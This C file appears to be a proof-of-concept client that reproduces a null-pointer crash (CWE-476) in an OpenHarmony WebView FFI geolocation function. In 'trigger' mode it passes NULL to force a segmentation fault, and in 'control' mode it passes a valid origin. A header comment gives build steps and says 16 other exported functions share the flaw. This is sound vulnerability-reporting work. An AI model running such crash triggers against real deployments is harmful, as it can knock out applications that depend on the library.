/* Malformed-input client for the OpenHarmony CJ WebView FFI.
 *
 * Case: webview-cj-ffi-null-cstr (CWE-476)
 * Source: base/web/webview/interfaces/kits/cj/src/geolocation_permission_ffi.cpp:31
 *         void FfiOHOSGeolocationAllowGeolocation(char* origin, bool incognito, int32_t* errCode)
 *         { std::string originStr = std::string(origin); ... }
 *
 * std::string(const char*) requires a non-null argument: the constructor calls
 * strlen first, so NULL faults inside the call instead of returning an error.
 * The same shape appears in 17 exported entry points of this component,
 * including the HTTP credential setters and the RunJavaScript family.
 *
 * Build note: cj_webview is not produced by this product, and the whole CJ FFI
 * dependency chain currently cannot be loaded here (the tree's libhilog.so
 * exports no HiLog symbols — see docs/analysis section 9). The client is
 * written against the exported C ABI so it runs as soon as a library exists.
 *
 *   cc -O1 -g -o poc_webview poc.c -ldl
 *   ./poc_webview <lib.so> trigger|control
 *
 * Expected: trigger terminates with SIGSEGV (139); control returns normally,
 * showing the fault is specific to the null argument rather than the ABI.
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

typedef void (*allow_geolocation_fn)(char *origin, bool incognito, int32_t *errCode);

int main(int argc, char **argv)
{
    if (argc != 3 || (strcmp(argv[2], "trigger") && strcmp(argv[2], "control"))) {
        fprintf(stderr, "usage: %s <lib.so> trigger|control\n", argv[0]);
        return 2;
    }
    void *lib = dlopen(argv[1], RTLD_LAZY | RTLD_LOCAL);
    if (!lib) {
        fprintf(stderr, "load_error=%s\n", dlerror());
        return 3;
    }
    allow_geolocation_fn allow = (allow_geolocation_fn)dlsym(lib, "FfiOHOSGeolocationAllowGeolocation");
    if (!allow) {
        fprintf(stderr, "missing FfiOHOSGeolocationAllowGeolocation\n");
        return 4;
    }

    char *origin = strcmp(argv[2], "trigger") ? (char *)"https://example.com" : NULL;
    int32_t err = 0;
    printf("case=webview_geolocation_%s origin=%s\n", argv[2], origin ? origin : "NULL");
    fflush(stdout);

    allow(origin, false, &err);
    printf("case=webview_geolocation_%s returned err=%d\n", argv[2], err);
    return 0;
}
